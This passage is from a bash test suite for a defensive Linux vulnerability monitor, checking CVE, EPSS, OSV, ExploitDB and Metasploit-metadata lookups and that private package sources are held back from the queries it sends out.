    jq -e '.trivyWithCveCve == "CVE-2099-0099"' <<<"$model_test"
  t "SentryModel.trivyRow: unfixed is false when a fixedVersion is present" \
    jq -e '.trivyWithCveUnfixed == false' <<<"$model_test"
  t "SentryModel.trivyRow: a non-CVE id (e.g. GHSA) is not treated as a CVE" \
    jq -e '.trivyNoFixCve == ""' <<<"$model_test"
  t "SentryModel.trivyRow: unfixed is true when fixedVersion is empty" \
    jq -e '.trivyNoFixUnfixed == true' <<<"$model_test"
  t "SentryModel.trivyRows: filters to only trivy-type rows" \
    jq -e '.trivyRowsFilteredCount == 1' <<<"$model_test"
  t "SentryModel.osvRow: type is osv" \
    jq -e '.osvType == "osv"' <<<"$model_test"
  t "SentryModel.osvRow: firstCve picks up a CVE alias when present" \
    jq -e '.osvCve == "CVE-2020-28500"' <<<"$model_test"
  t "SentryModel.osvRow: firstCve is empty when there is no CVE alias" \
    jq -e '.osvNoAliasCve == ""' <<<"$model_test"
  t "regression: 'arguments' is array-like but not Array.isArray" \
    jq -e '.isArrayLikeRealArray == false' <<<"$model_test"
  t "regression: firstCve works on a non-Array.isArray array-like (ListView modelData shape)" \
    jq -e '.duckTypedCve == "CVE-2026-4242"' <<<"$model_test"
  t "regression: hasExploit works on a non-Array.isArray array-like" \
    jq -e '.duckTypedExploit == true' <<<"$model_test"
  t "SentryModel.archFixState: command is always full-system update" \
    jq -e '.fixCommand == "sudo pacman -Syu"' <<<"$model_test"
  t "SentryModel.archFixState: packages passed through unmodified" \
    jq -e '.fixPackages == "foo=1.0;bar=2.0"' <<<"$model_test"
  t "SentryModel.archFixState: version passed through unmodified" \
    jq -e '.fixVersion == "3.0-1"' <<<"$model_test"
  t "SentryModel.archFixState: null when advisory has no fix released" \
    jq -e '.noFixState == null' <<<"$model_test"
  t "SentryModel.fixableSummary: counts only fixed, non-unfixed arch rows" \
    jq -e '.fixSumFixable == 2' <<<"$model_test"
  t "SentryModel.fixableSummary: total excludes non-arch rows" \
    jq -e '.fixSumTotal == 3' <<<"$model_test"
  t "SentryModel.archFixState: null for non-arch row types" \
    jq -e '.nonArchFixState == null' <<<"$model_test"
  t "SentryModel.parsePackageList: parses multiple valid lines" \
    jq -e '.pkgNames == "foo,bar-bin,baz"' <<<"$model_test"
  t "SentryModel.parsePackageList: preserves versions in order" \
    jq -e '.pkgVersions == "1.0-1,2.3.4-1,5.6.7-2"' <<<"$model_test"
  t "SentryModel.parsePackageList: skips the blank line" \
    jq -e '.pkgCount == 3' <<<"$model_test"
  t "SentryModel.sortByName: case-insensitive alphabetical order" \
    jq -e '.sortedNames == "alpha,Middle,zeta"' <<<"$model_test"
  t "SentryModel.isWatched: true when CVE is in the watchlist" \
    jq -e '.isWatchedTrue == true' <<<"$model_test"
  t "SentryModel.isWatched: false for an empty watchlist" \
    jq -e '.isWatchedFalse == false' <<<"$model_test"
  t "SentryModel.isDismissed: true when CVE is in the dismissed list" \
    jq -e '.isDismissedTrue == true' <<<"$model_test"
  t "SentryModel.isDismissed: false for an empty dismissed list" \
    jq -e '.isDismissedFalse == false' <<<"$model_test"
  t "SentryModel.filterOutDismissed: drops the dismissed row, keeps the other" \
    jq -e '.dismissKeptIds == "AVG-99"' <<<"$model_test"
  t "SentryModel.filterOutDismissed: dismissal overrides a watchlist-kept row" \
    jq -e '.dismissAfterWatchOverride == true' <<<"$model_test"
  t "SentryModel.filterByThresholdOrWatched: keeps a watched row below threshold" \
    jq -e '.filteredKeptIds == "AVG-99"' <<<"$model_test"
  t "SentryModel.appendHistoryPoint: caps length at maxPoints" \
    jq -e '.histLen == 3' <<<"$model_test"
  t "SentryModel.appendHistoryPoint: drops oldest point first" \
    jq -e '.histFirstBadge == 2' <<<"$model_test"
  t "SentryModel.sparklinePoints: flat series renders equal y values" \
    jq -e '.sparkFlatYsMatch == true' <<<"$model_test"
  t "SentryModel.sparklinePoints: x increases across points" \
    jq -e '.sparkRangeMonotonic == true' <<<"$model_test"
  t "SentryModel.sparklinePoints: empty history yields no points" \
    jq -e '.sparkEmptyLen == 0' <<<"$model_test"
  t "SentryModel.isWithinDnd: same-day window matches inside" \
    jq -e '.dndSameDayIn == true' <<<"$model_test"
  t "SentryModel.isWithinDnd: same-day window excludes outside" \
    jq -e '.dndSameDayOut == false' <<<"$model_test"
  t "SentryModel.isWithinDnd: overnight window matches late evening" \
    jq -e '.dndOvernightLateIn == true' <<<"$model_test"
  t "SentryModel.isWithinDnd: overnight window matches early morning" \
    jq -e '.dndOvernightEarlyIn == true' <<<"$model_test"
  t "SentryModel.isWithinDnd: overnight window excludes midday" \
    jq -e '.dndOvernightOut == false' <<<"$model_test"
  t "SentryModel.isWithinDnd: malformed time input fails open (false)" \
    jq -e '.dndBadInput == false' <<<"$model_test"
elif command -v node >/dev/null; then
  t "SentryModel.js tests run without crashing" false
else
  echo "  SKIP  SentryModel.js (node unavailable)"
fi

unset XDG_RUNTIME_DIR PATH FAKE_INSTALLED SENTRY_TEST_PACMAN
export XDG_RUNTIME_DIR="$old_runtime"
export PATH="$old_path"
export FAKE_INSTALLED="$old_fake"

echo
echo "== cve-fetch live =="

if curl -fsS --max-time 8 -o /dev/null "https://cveawg.mitre.org/api/cve/CVE-2024-6387" 2>/dev/null; then
  cve_out=$(./cve-fetch CVE-2024-6387)
  cve_json=$(jq -c . <<<"$cve_out")
  t "cve-fetch returns a real CVE with description and id" \
    jq -e '.ok == true and .id == "CVE-2024-6387" and (.description | length > 20)' <<<"$cve_json"
  cve_ssvc=$(./cve-fetch CVE-2021-44228)
  t "cve-fetch reads CISA's SSVC triage (Log4Shell: active, automatable, total)" \
    jq -e '.ssvc == {"exploitation":"active","automatable":"yes","technicalImpact":"total"}' <<<"$cve_ssvc"
  cve_nossvc=$(./cve-fetch CVE-1999-0001)
  t "cve-fetch ssvc is null when CISA has not assessed the CVE" \
    jq -e '.ok == true and .ssvc == null' <<<"$cve_nossvc"
else
  echo "  SKIP  cve-fetch live (cve.org unreachable)"
fi

cve_bad=$(./cve-fetch "NOT-A-CVE")
cve_bad_json=$(jq -c . <<<"$cve_bad")
t "cve-fetch returns an error object for an unknown id" \
  jq -e '.ok == false and (.error | length > 0)' <<<"$cve_bad_json"

cve_none=$(./cve-fetch 2>/dev/null)
t "cve-fetch without an id is an error object, not a crash" jq -e '.ok == false and (.error | test("expects a CVE id"))' <<<"$cve_none"

echo
echo "== epss-fetch live =="

if curl -fsS --max-time 8 -o /dev/null "https://api.first.org/data/v1/epss?cve=CVE-2024-6387" 2>/dev/null; then
  epss_out=$(./epss-fetch CVE-2024-6387 CVE-2024-3094)
  epss_json=$(jq -c . <<<"$epss_out")
  t "epss-fetch returns scores for two CVEs" \
    jq -e '.ok == true and .count == 2' <<<"$epss_json"
  t "epss-fetch score has epss and percentile" \
    jq -e '.scores["CVE-2024-6387"] | (.epss | length > 0) and (.percentile | length > 0)' <<<"$epss_json"
else
  echo "  SKIP  epss-fetch live (FIRST.org unreachable)"
fi

t "epss-fetch returns error for bad CVE format" \
  bash -c 'out=$(./epss-fetch "NOT-A-CVE"); echo "$out" | jq -e ".ok == false"'

echo
echo "== exploitdb-fetch =="

envx=$(new_env); mkdir -p "$envx/omarchy-cyber-sentry"; chmod 700 "$envx"
printf 'id,file,description\n1,a,"Longer number",CVE-2021-31566\n2,b,"Exact",CVE-2022-0847;OSVDB-1\n3,c,"Other",\n' >"$envx/omarchy-cyber-sentry/exploitdb.csv"
t "exploitdb-fetch: a CVE matches only its whole number" \
  jq -e '.matches == {"CVE-2022-0847": ["Exact"]}' <<<"$(XDG_RUNTIME_DIR="$envx" ./exploitdb-fetch CVE-2021-3156 CVE-2022-0847)"

echo
echo "== exploitdb-fetch live =="

if curl -fsS --max-time 12 -o /dev/null "https://gitlab.com/exploit-database/exploitdb/-/raw/main/files_exploits.csv" 2>/dev/null; then
  edb_out=$(./exploitdb-fetch CVE-2024-6387)
  edb_json=$(jq -c . <<<"$edb_out")
  t "exploitdb-fetch finds OpenSSH exploit for CVE-2024-6387" \
    jq -e '.ok == true and (.matches["CVE-2024-6387"] | length > 0)' <<<"$edb_json"
else
  echo "  SKIP  exploitdb-fetch live (ExploitDB unreachable)"
fi

echo
echo "== osv-fetch =="

env4=$(new_env)
mkdir -p "$env4/bin" "$env4/cache/omarchy-cyber-sentry"

cat >"$env4/bin/fake-npm" <<'EOF'
#!/bin/bash
echo '{"dependencies":{"lodash":{"version":"4.17.15"}}}'
EOF
chmod +x "$env4/bin/fake-npm"

export XDG_RUNTIME_DIR="$env4/cache"
export SENTRY_TEST_NPM="$env4/bin/fake-npm"
export SENTRY_TEST_PIP=/nonexistent
export SENTRY_TEST_CARGO=/nonexistent
export SENTRY_TEST_GO=/nonexistent
export SENTRY_TEST_MISE_DIR=/nonexistent
# These check the lookup itself; the fakes record no registry, so send them.
export SENTRY_OSV_UNCONFIRMED=1

osv_out=$(./osv-fetch --force 2>&1)
osv_json=$(jq -c . <<<"$osv_out" 2>/dev/null || echo "{}")

t "osv-fetch scans exactly the one fake-npm global package" \
  jq -e '.scanned == 1' <<<"$osv_json"
t "osv-fetch finds real OSV vulnerabilities for lodash 4.17.15" \
  jq -e '.ok == true and (.count > 0)' <<<"$osv_json"
t "osv-fetch finding carries ecosystem, package, version, severity" \
  jq -e '.findings[0] | (.ecosystem == "npm") and (.package == "lodash") and (.version == "4.17.15") and (.severity | length > 0)' <<<"$osv_json"
t "osv-fetch normalizes OSV's MODERATE severity to MEDIUM" \
  jq -e '[.findings[] | select(.id == "GHSA-29mw-wpgm-hmr9")][0].severity == "MEDIUM"' <<<"$osv_json"
t "osv-fetch surfaces the CVE alias for watchlist/EPSS enrichment" \
  jq -e '[.findings[] | select(.id == "GHSA-29mw-wpgm-hmr9")][0].aliases | index("CVE-2020-28500") != null' <<<"$osv_json"

t "osv-fetch marks ordinary vulnerabilities as not malicious" \
  jq -e '[.findings[].malicious] | all(. == false)' <<<"$osv_json"

# A known-malicious npm package (flatmap-stream, the event-stream payload):
# OSV returns both MAL- and CWE-506 GHSA entries for it.
env4m=$(new_env)
mkdir -p "$env4m/bin" "$env4m/cache"
cat >"$env4m/bin/fake-npm" <<'EOF'
#!/bin/bash
echo '{"dependencies":{"flatmap-stream":{"version":"0.1.1"}}}'
EOF
chmod +x "$env4m/bin/fake-npm"
export XDG_RUNTIME_DIR="$env4m/cache"
export SENTRY_TEST_NPM="$env4m/bin/fake-npm"
osv_mal=$(./osv-fetch --force 2>/dev/null)
t "osv-fetch flags a MAL- finding as malicious and CRITICAL" \
  jq -e '[.findings[] | select(.id | startswith("MAL-"))] | length > 0 and all(.malicious == true and .severity == "CRITICAL")' <<<"$osv_mal"
t "osv-fetch flags a CWE-506 GitHub malware advisory as malicious" \
  jq -e '[.findings[] | select(.id == "GHSA-9x64-5r7x-2q53")][0].malicious == true' <<<"$osv_mal"

# All four ecosystem tools absent: not an error, just nothing scanned.
env5=$(new_env)
mkdir -p "$env5/cache/omarchy-cyber-sentry"
export XDG_RUNTIME_DIR="$env5/cache"
export SENTRY_TEST_NPM=/nonexistent
export SENTRY_TEST_PIP=/nonexistent
export SENTRY_TEST_CARGO=/nonexistent
export SENTRY_TEST_GO=/nonexistent
export SENTRY_TEST_MISE_DIR=/nonexistent

osv_empty_out=$(./osv-fetch --force 2>&1)
osv_empty_json=$(jq -c . <<<"$osv_empty_out" 2>/dev/null || echo "{}")
t "osv-fetch with no ecosystem tools present is ok:true with 0 scanned, not an error" \
  jq -e '.ok == true and .scanned == 0 and .count == 0' <<<"$osv_empty_json"

# Programs in ~/go/bin: private Go modules are never sent (same rule as
# binaudit-fetch). SENTRY_OSV_MAX_PACKAGES=0 keeps these runs offline: the
# private filter runs before the cap, so skippedPrivate is still counted.
env6=$(new_env)
mkdir -p "$env6/cache/omarchy-cyber-sentry" "$env6/gobin" "$env6/home/.config/go"
cat >"$env6/fake-go" <<'EOF'
#!/bin/bash
# fake `go version -m FILE`: the module path and version are the file's text
# A third word "checkout" makes it a program built from a checkout instead.
read -r mod ver how <"$3"
if [[ $how == checkout ]]; then printf '%s: go1.22.0\n\tpath\t%s\n\tmod\t%s\t%s\t\n\tbuild\tvcs=git\n' "$3" "$mod" "$mod" "$ver"
else printf '%s: go1.22.0\n\tpath\t%s\n\tmod\t%s\t%s\th1:x\n' "$3" "$mod" "$mod" "$ver"; fi
EOF
chmod +x "$env6/fake-go"
i=0
for m in "git.corp.example/tool v1.0.0" "github.com/acme2/cli v0.3.0" "mytool/cmd v0.0.1" "github.com/public/tool v1.2.3"; do
  i=$((i + 1)); echo "$m" >"$env6/gobin/tool$i"; chmod +x "$env6/gobin/tool$i"
done
echo 'GOPRIVATE=git.corp.example' >"$env6/home/.config/go/env"
osv_go() {
  XDG_RUNTIME_DIR="$env6/cache" SENTRY_TEST_GO="$env6/fake-go" SENTRY_TEST_GOBIN_DIR="$env6/gobin" \
  SENTRY_TEST_GO_ENV="$env6/home/.config/go/env" SENTRY_OSV_MAX_PACKAGES=0 "$@" ./osv-fetch --force 2>/dev/null
}
t "osv-fetch: GOPRIVATE, a Go class pattern and a local name keep ~/go/bin modules from being sent" \
  jq -e '.ok == true and .skippedPrivate == 3' <<<"$(osv_go env SENTRY_PRIVATE_PATTERNS='github.com/acme[0-9]/')"
t "osv-fetch: a private pattern Go can't read holds back every Go module" \
  jq -e '.ok == true and .skippedPrivate == 4' <<<"$(osv_go env SENTRY_PRIVATE_PATTERNS='github.com/acme[')"
t "osv-fetch: with the option off, no module is held back" \
  jq -e '.ok == true and .skippedPrivate == 0' <<<"$(osv_go env SENTRY_SKIP_PRIVATE=0)"
# Go's settings file is found the way Go finds it ($GOENV first), with no
# test seam in the way; rules that exist but can't be read hold everything.
osv_goenv() {
  env -u SENTRY_TEST_GO_ENV -u XDG_CONFIG_HOME -u GOPRIVATE -u GONOSUMDB -u GONOPROXY -u GOROOT -u GOSUMDB -u SENTRY_OSV_UNCONFIRMED \
    HOME="$env6/home2" XDG_RUNTIME_DIR="$env6/cache" SENTRY_TEST_GO="$env6/fake-go" SENTRY_TEST_GOBIN_DIR="$env6/gobin" \
    SENTRY_TEST_GOROOT="$env6/noroot" SENTRY_OSV_MAX_PACKAGES=0 "$@" ./osv-fetch --force 2>/dev/null
}
mkdir -p "$env6/home2" "$env6/alt"
printf 'GOPRIVATE=git.corp.example,github.com/acme2' >"$env6/alt/go.env"   # no final newline, as Go allows
t "osv-fetch: private rules in the file \$GOENV names are honoured" \
  jq -e '.skippedPrivate == 3' <<<"$(osv_goenv GOENV="$env6/alt/go.env")"
mkdir -p "$env6/xdg/go"; echo 'GOPRIVATE=git.corp.example' >"$env6/xdg/go/env"
t "osv-fetch: without \$GOENV the file under an absolute \$XDG_CONFIG_HOME is read" \
  jq -e '.skippedPrivate == 2' <<<"$(osv_goenv XDG_CONFIG_HOME="$env6/xdg")"
t "osv-fetch: GOENV=off means no settings file, as in Go" \
  jq -e '.skippedPrivate == 1' <<<"$(osv_goenv GOENV=off XDG_CONFIG_HOME="$env6/xdg")"
cp "$env6/alt/go.env" "$env6/alt/locked.env"; chmod 000 "$env6/alt/locked.env"
t "osv-fetch: a Go settings file that can't be read holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV="$env6/alt/locked.env")"
chmod 600 "$env6/alt/locked.env"
t "osv-fetch: a relative \$GOENV (depends on Go's working folder) holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV=rel/go.env)"
mkdir -p "$env6/goroot"; echo 'GOPRIVATE=github.com/acme2' >"$env6/goroot/go.env"
t "osv-fetch: private rules in \$GOROOT/go.env are honoured" \
  jq -e '.skippedPrivate == 2' <<<"$(osv_goenv GOROOT="$env6/goroot")"
# Without the public checksum database any module could be private: GOSUMDB
# is resolved as Go resolves it (checked against go env GOSUMDB, Go 1.26).
t "osv-fetch: GOSUMDB=off holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV=off GOSUMDB=off)"
t "osv-fetch: another checksum database holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV=off GOSUMDB=sum.corp.example)"
t "osv-fetch: sum.golang.org through a mirror URL is still the public database" \
  jq -e '.skippedPrivate == 1' <<<"$(osv_goenv GOENV=off GOSUMDB='sum.golang.org https://goproxy.example/sumdb/sum.golang.org')"
printf 'GOSUMDB=off\n' >"$env6/alt/sumoff.env"
t "osv-fetch: GOSUMDB=off in the user's Go settings file holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV="$env6/alt/sumoff.env")"
printf 'GOSUMDB=off\nGOSUMDB=sum.golang.org\n' >"$env6/alt/sumlast.env"
t "osv-fetch: in a Go settings file the last GOSUMDB wins, as in Go" \
  jq -e '.skippedPrivate == 1' <<<"$(osv_goenv GOENV="$env6/alt/sumlast.env")"
mkdir -p "$env6/rootoff"; echo 'GOSUMDB=off' >"$env6/rootoff/go.env"
t "osv-fetch: GOSUMDB=off in \$GOROOT/go.env holds every Go module back" \
  jq -e '.skippedPrivate == 4' <<<"$(osv_goenv GOENV=off GOROOT="$env6/rootoff")"
printf 'GOSUMDB=sum.golang.org\n' >"$env6/alt/sumpub.env"
t "osv-fetch: the user's file overrides \$GOROOT/go.env, as in Go" \
  jq -e '.skippedPrivate == 1' <<<"$(osv_goenv GOENV="$env6/alt/sumpub.env" GOROOT="$env6/rootoff")"
t "osv-fetch: a set GOSUMDB in the environment overrides the files" \
  jq -e '.skippedPrivate == 1' <<<"$(osv_goenv GOENV="$env6/alt/sumoff.env" GOSUMDB=sum.golang.org)"
# Only `go install module@version` (checksum recorded, no VCS details)
# confirms a Go program is public; one built from a checkout is held back.
mkdir -p "$env6/gobin2"
echo "github.com/corp/tool v1.0.0 checkout" >"$env6/gobin2/built"; echo "github.com/public/tool v1.2.3" >"$env6/gobin2/installed"
chmod +x "$env6/gobin2"/*
t "osv-fetch: a Go program built from a checkout is held back as unconfirmed" \
  jq -e '.skippedUnconfirmed == 1 and .skippedPrivate == 0' <<<"$(osv_goenv GOENV=off SENTRY_TEST_GOBIN_DIR="$env6/gobin2" SENTRY_TEST_NPM=/nonexistent)"
t "osv-fetch: the unconfirmed setting sends a Go program built from a checkout" \
  jq -e '.skippedUnconfirmed == 0' <<<"$(osv_goenv GOENV=off SENTRY_TEST_GOBIN_DIR="$env6/gobin2" SENTRY_TEST_NPM=/nonexistent SENTRY_OSV_UNCONFIRMED=1)"

# pip, npm and cargo: only packages from the public registries are sent.
# The fakes print the real formats (cargo 1.100, npm 11, pip 26).
env7=$(new_env)
mkdir -p "$env7/cache/omarchy-cyber-sentry" "$env7/home" "$env7/bin"
cat >"$env7/bin/cargo" <<'EOF'
#!/bin/bash
printf '%s\n' 'ripgrep v14.1.1:' '    rg' 'mytool v0.1.0 (/home/me/src/mytool):' '    mytool' \
  'gittool v0.1.0 (https://git.corp.example/gittool#9caaac80):' '    gittool'
EOF
cat >"$env7/bin/npm" <<'EOF'
#!/bin/bash
echo '{"dependencies":{"is-number":{"version":"7.0.0"},"pubtool":{"version":"1.0.0","resolved":"https://registry.npmjs.org/pubtool/-/pubtool-1.0.0.tgz"},"@corp/tool":{"version":"1.0.0","resolved":"file:../../src/tool"},
  "@acme/lib":{"version":"3.0.0"},"leftpad":{"version":"1.3.0","resolved":"https://npm.corp.example/leftpad/-/leftpad-1.3.0.tgz"}}}'
EOF
cat >"$env7/bin/pip" <<'EOF'
#!/bin/bash
[[ $1 == inspect ]] && echo '{"installed":[{"metadata":{"name":"requests","version":"2.32.0"},"direct_url":null},
  {"metadata":{"name":"corptool","version":"1.0.0"},"direct_url":{"url":"file:///home/me/corptool","dir_info":{}}}]}'
EOF
chmod +x "$env7/bin"/*
printf '@acme:registry=https://npm.acme.example/\n' >"$env7/home/.npmrc"
osv_pkgs() {
  env -u PIP_INDEX_URL -u PIP_EXTRA_INDEX_URL -u PIP_FIND_LINKS -u PIP_CONFIG_FILE -u npm_config_registry -u NPM_CONFIG_REGISTRY \
    -u NPM_CONFIG_USERCONFIG -u npm_config_userconfig -u XDG_CONFIG_HOME -u SENTRY_OSV_UNCONFIRMED \
    HOME="$env7/home" XDG_RUNTIME_DIR="$env7/cache" SENTRY_TEST_CARGO="$env7/bin/cargo" SENTRY_TEST_NPM="$env7/bin/npm" \
    SENTRY_TEST_PIP="$env7/bin/pip" SENTRY_TEST_GO=/nonexistent SENTRY_TEST_MISE_DIR=/nonexistent SENTRY_OSV_MAX_PACKAGES=0 \
    "$@" ./osv-fetch --force 2>/dev/null
}
t "osv-fetch: path and git cargo installs, folder and other-registry npm installs, a .npmrc scope and a pip folder install are not sent" \
  jq -e '.ok == true and .skippedPrivate == 6' <<<"$(osv_pkgs)"
t "osv-fetch: with the option off, nothing is held back" \
  jq -e '.skippedPrivate == 0' <<<"$(osv_pkgs SENTRY_SKIP_PRIVATE=0)"
t "osv-fetch: pip set to another index holds back every pip package" \
  jq -e '.skippedPrivate == 7' <<<"$(osv_pkgs PIP_INDEX_URL=https://pypi.corp.example/simple)"
printf '[global]\nextra-index-url = https://pypi.corp.example/simple\n' >"$env7/home/pip.conf"
t "osv-fetch: a pip.conf extra index holds back every pip package" \
  jq -e '.skippedPrivate == 7' <<<"$(osv_pkgs PIP_CONFIG_FILE="$env7/home/pip.conf")"
t "osv-fetch: npm set to another default registry holds back every npm package" \
  jq -e '.skippedPrivate == 8' <<<"$(osv_pkgs npm_config_registry=https://npm.corp.example/)"
chmod 000 "$env7/home/.npmrc"
t "osv-fetch: an npm settings file that can't be read holds back every npm package" \
  jq -e '.skippedPrivate == 8' <<<"$(osv_pkgs)"
chmod 600 "$env7/home/.npmrc"
# A local path in a cargo source is never part of what is sent, even with
# the option off: check what the request would carry.
mkdir -p "$env7/net"
printf '#!/bin/bash\nwhile (( $# )); do [[ $1 == -d ]] && { printf "%%s\\n" "$2" >>"%s/net/sent.log"; shift; }; shift; done\necho "{}"\n' "$env7" >"$env7/net/curl"
chmod +x "$env7/net/curl"
sed "s|^readonly SENTRY_BIN_CURL=/usr/bin/curl|readonly SENTRY_BIN_CURL=$env7/net/curl|" _sentry-lib.sh >"$env7/net/_sentry-lib.sh"
cp osv-fetch "$env7/net/osv-fetch"
(cd "$env7/net" && env HOME="$env7/home" XDG_RUNTIME_DIR="$env7/cache" SENTRY_TEST_CARGO="$env7/bin/cargo" SENTRY_TEST_NPM=/nonexistent \
  SENTRY_TEST_PIP=/nonexistent SENTRY_TEST_GO=/nonexistent SENTRY_TEST_MISE_DIR=/nonexistent SENTRY_SKIP_PRIVATE=0 ./osv-fetch --force >/dev/null 2>&1)
t "osv-fetch: a cargo install's local path is never sent, even with the option off" \
  bash -c "grep -q '\"mytool\"' '$env7/net/sent.log' && ! grep -q '/home/me' '$env7/net/sent.log' && grep -q '\"version\":\"0.1.0\"' '$env7/net/sent.log'"
# npm and pip don't record where a global package came from: without npm's
# public-registry record, or for any pip package, the origin is unconfirmed.
t "osv-fetch: npm and pip packages of unconfirmed origin are held back by default" \
  jq -e '.skippedUnconfirmed == 2 and .skippedPrivate == 6' <<<"$(osv_pkgs)"
t "osv-fetch: the unconfirmed setting sends them, and still holds the private ones" \
  jq -e '.skippedUnconfirmed == 0 and .skippedPrivate == 6' <<<"$(osv_pkgs SENTRY_OSV_UNCONFIRMED=1)"
mkdir -p "$env7/mise/node/1.0.0/lib/node_modules/"{bare,pub} "$env7/mise/python/3.0.0/lib/python3.0/site-packages/bare-1.0.dist-info"
echo '{"name":"bare","version":"1.0.0"}' >"$env7/mise/node/1.0.0/lib/node_modules/bare/package.json"
echo '{"name":"pub","version":"1.0.0","_resolved":"https://registry.npmjs.org/pub/-/pub-1.0.0.tgz"}' >"$env7/mise/node/1.0.0/lib/node_modules/pub/package.json"
printf 'Name: barepy\nVersion: 1.0\n' >"$env7/mise/python/3.0.0/lib/python3.0/site-packages/bare-1.0.dist-info/METADATA"
: >"$env7/net/sent.log"; cp osv-fetch "$env7/net/osv-fetch"
(cd "$env7/net" && env -u PIP_INDEX_URL -u PIP_EXTRA_INDEX_URL -u PIP_FIND_LINKS -u PIP_CONFIG_FILE -u npm_config_registry -u NPM_CONFIG_REGISTRY \
  -u NPM_CONFIG_USERCONFIG -u npm_config_userconfig -u XDG_CONFIG_HOME -u SENTRY_SKIP_PRIVATE -u SENTRY_OSV_UNCONFIRMED \
  HOME="$env7/home" XDG_RUNTIME_DIR="$env7/cache" SENTRY_TEST_CARGO="$env7/bin/cargo" SENTRY_TEST_NPM="$env7/bin/npm" \
  SENTRY_TEST_PIP="$env7/bin/pip" SENTRY_TEST_GO=/nonexistent SENTRY_TEST_MISE_DIR="$env7/mise" ./osv-fetch --force >/dev/null 2>&1)
t "osv-fetch: by default only confirmed public packages are sent (cargo crates.io, npm with a public-registry record, mise included)" \
  bash -c "[[ \$(jq -r '.package.name' '$env7/net/sent.log' | sort | tr '\n' ' ') == 'pub pubtool ripgrep ' ]]"

lim=$(osv_pkgs SENTRY_OSV_UNCONFIRMED=1)
t "osv-fetch: packages past the limit are counted, not dropped silently" jq -e '.scanned == 0 and .overLimit == 4' <<<"$lim"
t "osv-fetch: under the limit nothing is reported as left out" \
  jq -e '.scanned == 0 and .overLimit == 0' <<<"$(osv_pkgs SENTRY_TEST_CARGO=/nonexistent SENTRY_TEST_NPM=/nonexistent SENTRY_TEST_PIP=/nonexistent)"

# mise-managed installs are read from disk; alias symlinks are not re-read.
env5b=$(new_env)
mkdir -p "$env5b/cache" "$env5b/mise/node/1.0.0/lib/node_modules/lodash" \
  "$env5b/mise/python/3.0.0/lib/python3.0/site-packages/requests-2.0.0.dist-info"
echo '{"name":"lodash","version":"4.17.15"}' >"$env5b/mise/node/1.0.0/lib/node_modules/lodash/package.json"
printf 'Metadata-Version: 2.1\nName: requests\nVersion: 2.0.0\n' >"$env5b/mise/python/3.0.0/lib/python3.0/site-packages/requests-2.0.0.dist-info/METADATA"
ln -s 1.0.0 "$env5b/mise/node/latest"
export XDG_RUNTIME_DIR="$env5b/cache"
export SENTRY_TEST_MISE_DIR="$env5b/mise"
osv_mise=$(./osv-fetch --force 2>/dev/null)
t "osv-fetch scans mise packages once each" jq -e '.scanned == 2' <<<"$osv_mise"

# Offline must be an error when nothing is saved, or marked stale when it is.
export https_proxy=http://127.0.0.1:9
osv_stale=$(./osv-fetch --force 2>/dev/null)
t "osv-fetch offline with saved data is marked stale" jq -e '.ok == true and .stale == true' <<<"$osv_stale"
for src in osv ghsa nvd arch kev alerts; do
  env5c=$(new_env); export XDG_RUNTIME_DIR="$env5c"
  off=$(./$src-fetch 2>/dev/null)
  t "$src-fetch offline with nothing saved is an error" jq -e '.ok == false' <<<"$off"
done
unset https_proxy SENTRY_OSV_UNCONFIRMED

unset SENTRY_TEST_NPM SENTRY_TEST_PIP SENTRY_TEST_CARGO SENTRY_TEST_GO SENTRY_TEST_MISE_DIR
export XDG_RUNTIME_DIR="$old_runtime"

echo
echo "== weapon-fetch =="

envw=$(new_env); mkdir -p "$envw/rt" "$envw/feeds"; chmod 700 "$envw/rt"
cat >"$envw/feeds/msf.json" <<'EOF'
{"exploit/a":{"type":"exploit","rank":600,"name":"Good one","references":["CVE-2026-1111","URL-x"]},
 "exploit/b":{"type":"exploit","rank":300,"name":"Weaker","references":["CVE-2026-1111","CVE-2026-2222"]},
 "auxiliary/c":{"type":"auxiliary","rank":600,"name":"Scanner","references":["CVE-2026-3333"]},
 "exploit/d":{"type":"exploit","rank":"bogus","name":"Odd","references":["not-a-cve"]}}
EOF
printf '%s\n' '{"ID":"CVE-2026-1111","Info":{}}' '{"ID":"CVE-2026-4444","Info":{}}' '{"ID":"junk"}' >"$envw/feeds/nuclei.json"
# curl only does https here, so serve the fixtures through a file:// seam.
weapon() { XDG_RUNTIME_DIR="$envw/rt" SENTRY_TEST_MSF_URL="$1" SENTRY_TEST_NUCLEI_URL="$2" ./weapon-fetch --force 2>/dev/null; }
wj=$(weapon "https://127.0.0.1:9/none" "https://127.0.0.1:9/none")
t "weapon-fetch with no reachable index and nothing saved is an error" jq -e '.ok == false' <<<"$wj"
mkdir -p "$envw/rt/omarchy-cyber-sentry"; chmod 700 "$envw/rt/omarchy-cyber-sentry"
jq -c '[to_entries[] | .value | select(.type == "exploit") | {rank: (.rank | tonumber? // 0), name, cves: [.references[] | select(test("^CVE-[0-9]{4}-[0-9]+$"))]} | .cves[] as $c | {c: $c, rank, name}] | group_by(.c) | map(max_by(.rank) | {key: .c, value: {m: .rank, mn: .name}}) | from_entries' "$envw/feeds/msf.json" >"$envw/rt/omarchy-cyber-sentry/weapon-msf.json"
wj=$(weapon "https://127.0.0.1:9/none" "https://127.0.0.1:9/none")
t "weapon-fetch falls back to a saved Metasploit map and marks it stale" jq -e '.ok == true and .stale == true and .sources.metasploit == "stale" and .sources.nuclei == "error"' <<<"$wj"
# Now the script's own reduction, from fixture feeds.
mv "$envw/feeds/msf.json" "$envw/feeds/modules_metadata_base.json"; mv "$envw/feeds/nuclei.json" "$envw/feeds/cves.json"
wj=$(XDG_RUNTIME_DIR="$envw/rt" SENTRY_TEST_FEED_DIR="$envw/feeds" SENTRY_TEST_NUCLEI_URL="https://127.0.0.1:9/cves.json" ./weapon-fetch --force 2>/dev/null)
t "weapon-fetch keeps the best exploit module per CVE, ignores scanners" jq -e '.sources == {"metasploit":"ok","nuclei":"ok"} and .matches["CVE-2026-1111"].m == 600 and .matches["CVE-2026-2222"].m == 300 and (.matches["CVE-2026-3333"] == null)' <<<"$wj"
